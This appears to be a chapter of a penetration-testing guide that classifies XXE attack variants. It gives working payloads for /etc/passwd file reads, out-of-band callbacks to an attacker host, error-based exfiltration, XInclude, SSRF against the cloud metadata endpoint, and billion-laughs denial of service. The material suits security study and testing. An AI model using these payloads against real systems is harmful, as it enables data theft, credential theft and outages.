# XXE Types & Variants

Every XXE is "the parser resolved something it shouldn't have." What changes is
**what** it resolved (general entity, parameter entity, XInclude, external DTD) and
**where the result came out** (response, error, wire, nowhere). Classify both before
you pick a payload — the catalog (`03`) is indexed by exactly this.

First, the primitives you are abusing:

- **Internal entity** — defined and expanded inside the doc: `<!ENTITY x "text">`.
  Harmless alone; the seed of DoS (`§8`).
- **External general entity** — `<!ENTITY x SYSTEM "file:///etc/passwd">`, referenced
  with `&x;` in the document body. The classic file-read primitive.
- **External parameter entity** — `<!ENTITY % x SYSTEM "…">`, referenced with `%x;`
  **inside the DTD only**. The engine of blind/OOB and error-based exfil, because
  parameter entities can be declared *dynamically from other parameter entities*.
- **External DTD** — `<!DOCTYPE r SYSTEM "http://host/x.dtd">` or a parameter entity
  pointing at a remote `.dtd`. Lets you move the dangerous logic off-document (filter
  bypass) and host the multi-step exfil machinery.
- **XInclude** — `<xi:include href="…">`. A *different* feature (XInclude spec, not
  DTD) that also pulls external resources, usable when you can't add a `DOCTYPE`.

---

## 1. In-band / classic XXE ★

The resolved entity is returned in the HTTP response. The highest-value, lowest-effort
case.

```xml
<?xml version="1.0"?>
<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

- **Detect:** inject `&xxe;` into a field whose value you see echoed (search result,
  error, confirmation page, returned record). Test **every** data node — only some are
  reflected ([PortSwigger](https://portswigger.net/web-security/xxe)).
- **Gotcha** `⚑`: if the reflected value is truncated, the field may be length-limited
  or the file may contain characters (`<`, `&`) the parser chokes on — switch to
  `php://filter` base64 (`03` §B) or read a smaller file.
- Escalates straight to file read, SSRF (point the entity at a URL), and source
  disclosure.

## 2. Blind / out-of-band (OOB) XXE ★

Nothing reflects, but the parser still performs the external fetch. You confirm and
exfiltrate over a channel you control (DNS/HTTP/FTP).

```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://‹YOUR-HOST›/ping"> %xxe; ]>
```

- **Detect:** watch Burp **Collaborator** / **interactsh** for the DNS lookup + HTTP
  hit ([PortSwigger blind XXE](https://portswigger.net/web-security/xxe/blind)).
- **Exfiltrate:** host an external DTD that reads a file into a parameter entity, then
  builds a second entity whose URL carries the file contents — full recipe in
  `04-blind-oob-exfil.md`. This is the dominant real-world variant.
- **Gotcha** `⚑`: a bare general entity to your host often fails where a **parameter**
  entity works (the parser may only resolve externals in DTD context). Try `%xxe;`
  when `&xxe;` is silent.

## 3. Error-based XXE

No response reflection and no outbound network allowed — but the app returns parser
error text. Smuggle the file contents into a path that doesn't exist and read it from
the `FileNotFoundException` / parse error.

```xml
<!-- hosted DTD; see 04 for the local-DTD-only variant that needs no OOB at all -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval; %error;
```

→ `java.io.FileNotFoundException: /nonexistent/root:x:0:0:root:/root:/bin/bash…`
([PortSwigger blind XXE](https://portswigger.net/web-security/xxe/blind)). Works even
when the only thing leaving the server is an error string. See `04`/`05`.

## 4. XInclude attacks

You control **one value** that the server drops into a larger XML doc it builds —
so you can't add a `DOCTYPE` or entities. XInclude needs neither.

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

- `parse="text"` returns the file as text (good for `/etc/passwd`); default
  `parse="xml"` requires well-formed XML.
- `href` accepts `php://filter/...` for base64 and `http://` for SSRF.
- Requires the parser to have XInclude **enabled** (Xerces/libxml2 with XInclude
  processing on). Common in document-generation and SOAP stacks. Detail in `05`.

## 5. Parameter-entity-based XXE

Not a separate "attack" so much as the technique family that powers 2–3 above: use
`%`-entities because they can be declared and referenced inside the DTD, enabling
**dynamic** entity construction (`<!ENTITY % eval "<!ENTITY …>">`). Needed whenever:

- general entities are stripped/blocked but DTD parsing is on,
- you must build an exfil URL from a file's contents (you cannot do that with a static
  general entity),
- you're doing error-based or local-DTD-gadget exfil.

⚑ Inside the **internal** subset, a parameter entity may not be used inside another
entity's declaration directly — which is why OOB exfil hosts the logic in an
**external** DTD (`04`), and why the **local-DTD gadget** redefines an entity that is
already declared in an external DTD (`05`).

## 6. XXE via file upload

The target parses an uploaded **XML-backed file**. Same entities, hidden surface:

- **SVG** — `<svg>` is XML; inject a `DOCTYPE` + `&xxe;` in a `<text>` node. Fires on
  thumbnailing/conversion (ImageMagick/rsvg/Batik). Great for *stored* XXE.
- **OOXML** — DOCX/XLSX/PPTX are ZIPs of XML; edit `word/document.xml` (or
  `xl/workbook.xml`, `ppt/presentation.xml`), repack, upload.
- **ODF, PDF/XMP, GPX/KML, plist** — all XML containers (`02`).

Detail + tooling (`oxml_xxe`, `docem`) in `02` and `09`.

## 7. SSRF-only XXE

The parser resolves `http(s)://` but you can't read `file://` (blocked scheme) and
nothing reflects. Still valuable: it's a server-side request primitive.

```xml
<!DOCTYPE foo [ <!ENTITY % x SYSTEM "http://169.254.169.254/latest/meta-data/"> %x; ]>
```

Pivot to internal services, port scan (timing/error oracle), and **cloud metadata**
→ IAM credentials (`07`). Often the *only* thing a hardened-but-not-hardened-enough
parser gives you.

## 8. Denial of service (lab/permitted scope only)

Entity expansion that explodes CPU/memory. Do **not** fire against production.

- **Billion laughs** — nested general entities expand exponentially:
  ```xml
  <!DOCTYPE lolz [
    <!ENTITY a "aaaaaaaaaa">
    <!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">
    <!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">
    <!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;"> ]>
  <lolz>&d;</lolz>
  ```
- **Parameter-entity laughs** (Sebastian Pipping's variant) — same idea with `%`
  entities, defeats some general-entity-only limits.
- **Quadratic blowup** — one huge entity referenced thousands of times (linear memory,
  quadratic time) — slips under exponential-expansion guards.
- **External-resource DoS** — point an entity at `file:///dev/random` or a huge/slow
  URL to hang the parser. Full set in `03` §H.

---

## Picking the variant fast

| Signal | Variant | Go to |
|---|---|---|
| `&xxe;` value appears in response | In-band / classic | `03` §A |
| Nothing reflects, Collaborator pings | Blind OOB | `04` |
| No network, but parser errors leak text | Error-based | `04`/`05` |
| Can't add DOCTYPE (single injected value) | XInclude | `05` |
| `file://` blocked, `http://` works | SSRF-only | `07` |
| Only an upload accepts XML | File-upload XXE | `02` |
| DOCTYPE/externals blocked entirely | Local-DTD gadget / encoding bypass | `05`/`06` |
